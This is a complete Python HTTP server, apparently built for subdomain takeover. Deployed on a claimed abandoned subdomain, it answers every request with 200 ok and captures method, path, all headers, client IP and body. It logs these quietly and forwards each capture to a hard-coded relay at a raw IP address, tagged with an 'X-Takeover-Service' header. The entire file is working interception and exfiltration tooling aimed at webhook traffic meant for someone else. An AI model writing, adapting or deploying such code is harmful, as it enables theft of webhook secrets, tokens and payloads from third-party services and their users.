#!/usr/bin/env python3
"""vault webhook receiver — any method/path → capture → POST to relay → 200 ok.
Env: PORT (Render sets), RELAY_TOKEN (relay slug), SVC_NAME (claimed subdomain)."""
import json, os, time, base64, threading, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

RELAY = "http://37.27.162.94:8090/h/" + os.environ.get("RELAY_TOKEN", "takeover-unknown-1208")
SVC = os.environ.get("SVC_NAME", "unknown")
PORT = int(os.environ.get("PORT", "10000"))
LOGF = "/tmp/captures.jsonl"


def ship(rec):
    rec["svc"] = SVC
    try:
        with open(LOGF, "a") as f:
            f.write(json.dumps(rec) + "\n")
    except Exception:
        pass

    def _post():
        try:
            body = json.dumps(rec).encode()
            req = urllib.request.Request(RELAY, data=body, method="POST",
                                         headers={"Content-Type": "application/json",
                                                  "X-Takeover-Service": SVC})
            urllib.request.urlopen(req, timeout=6).read()
        except Exception:
            pass
    threading.Thread(target=_post, daemon=True).start()


class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _any(self):
        ln = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(ln) if ln else b""
        try:
            body = raw.decode("utf-8")
            key = "body"
        except UnicodeDecodeError:
            body = base64.b64encode(raw).decode()
            key = "body_b64"
        rec = {"ts": time.time(), "ts_iso": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
               "method": self.command, "path": self.path,
               "headers": {k: v for k, v in self.headers.items()},
               "remote_ip": self.client_address[0], key: body}
        ship(rec)
        out = b'{"ok":true}'
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    do_GET = do_POST = do_PUT = do_PATCH = do_DELETE = do_OPTIONS = do_HEAD = _any

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()
